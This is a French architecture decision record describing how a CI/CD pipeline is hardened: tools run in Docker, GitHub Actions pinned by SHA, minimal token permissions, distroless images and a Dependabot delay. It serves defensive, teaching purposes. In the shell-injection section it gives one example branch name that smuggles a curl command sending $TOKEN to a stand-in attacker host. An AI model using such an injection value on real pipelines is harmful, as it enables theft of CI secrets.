# ADR 0003 : Sécurisation de la chaîne CI/CD

- Statut : accepté
- Date : 17/12/2026

## Contexte

Le pipeline exécute du code tiers (actions GitHub, images Docker, dépendances) avec accès au dépôt et aux secrets. C'est une cible classique d'attaque de la « chaîne d'approvisionnement » (supply chain) : un attaquant compromet un outil utilisé par des milliers de projets, et tous ces projets exécutent son code. Les premières exécutions du pipeline (16 et 17/12/2026) ont été bloquées par Semgrep et Trivy. Chaque correctif est tracé ici.

## Décisions

### 1. Outils de sécurité lancés en conteneurs Docker

Gitleaks, Semgrep, KICS et Trivy sont lancés avec `docker run` plutôt qu'avec leurs actions du GitHub Marketplace.

- **Pourquoi** : les actions `trivy-action` et `kics-github-action` ont déjà été compromises. Par ailleurs, l'action officielle de Gitleaks exige une licence pour les organisations.
- **Limite** : les images sont encore appelées en `:latest`, une étiquette qui peut changer de contenu. Il faudra les épingler par digest (`@sha256:…`), comme les actions (point 2).

### 2. Actions épinglées par SHA de commit

```yaml
- uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
```

- **Ce que ça veut dire** : un tag comme `v7` est une étiquette que le propriétaire de l'action peut déplacer à tout moment vers un autre code, sans que personne ne le voie. Un SHA de commit (40 caractères) désigne un contenu exact, qui ne peut plus changer. « Épingler », c'est figer la version utilisée.
- **Pourquoi** : finding Semgrep `github-actions-mutable-action-tag`.
- **Mise à jour** : le commentaire `# v7.0.1` permet à Dependabot de reconnaître la version et de proposer les nouvelles, avec le nouveau SHA.

### 3. Aucune expression `${{ … }}` directement dans un `run:`

```yaml
# Interdit
run: docker build services/${{ inputs.service }}

# Correct
env:
  SERVICE: ${{ inputs.service }}
run: docker build "services/${SERVICE}"
```

- **Ce que ça veut dire** : GitHub remplace `${{ … }}` par sa valeur *avant* d'exécuter le script. Si cette valeur contient du texte choisi par quelqu'un (un nom de branche, un titre de PR…), ce texte devient du code exécuté. Un nom de branche comme `x"; curl attaquant.com?t=$TOKEN; "` suffirait à voler un secret. En passant par une variable d'environnement entre guillemets, la valeur reste du texte.
- **Pourquoi** : finding Semgrep `run-shell-injection`.

### 4. Permissions minimales du jeton GitHub

Le `GITHUB_TOKEN` est en lecture seule par défaut (`permissions: contents: read`). Seul le job qui publie l'image reçoit `packages: write`. Si un job est compromis, il ne peut rien modifier d'autre.

### 5. Images de base distroless

```dockerfile
FROM gcr.io/distroless/static-debian12:nonroot
```

- **Ce que ça veut dire** : une image « distroless » ne contient que le strict nécessaire pour lancer l'application, sans shell, sans gestionnaire de paquets, sans outils système. Elle tourne avec un utilisateur non administrateur (`nonroot`).
- **Pourquoi** : l'image fictive basée sur `nginx-unprivileged:alpine` était bloquée par Trivy (vulnérabilités HIGH ou CRITICAL). Moins de logiciels dans l'image, c'est moins de vulnérabilités et moins d'outils pour un attaquant.
- **Pour les vrais services** : utiliser la variante distroless adaptée au langage (Java, Python…) ou une image minimale équivalente.

### 6. Délai de 7 jours avant les mises à jour Dependabot

```yaml
cooldown:
  default-days: 7
```

- **Ce que ça veut dire** : Dependabot attend 7 jours après la sortie d'une nouvelle version avant de la proposer.
- **Pourquoi** : finding Semgrep `dependabot-missing-cooldown`. Une version piégée ou instable est généralement repérée et retirée dans les jours qui suivent sa publication.

## Conséquences

- Le pipeline bloque la PR dès qu'une de ces règles est enfreinte. C'est voulu : la sécurité est vérifiée à chaque changement, pas en fin de projet (*shift left*).
- Ces findings et leurs correctifs servent d'exemple concret de démarche DevSecOps pour la soutenance et alimentent le plan de remédiation.
- Reste à faire : épingler les images des outils par digest ; rendre KICS bloquant quand les manifests Kubernetes seront stables.
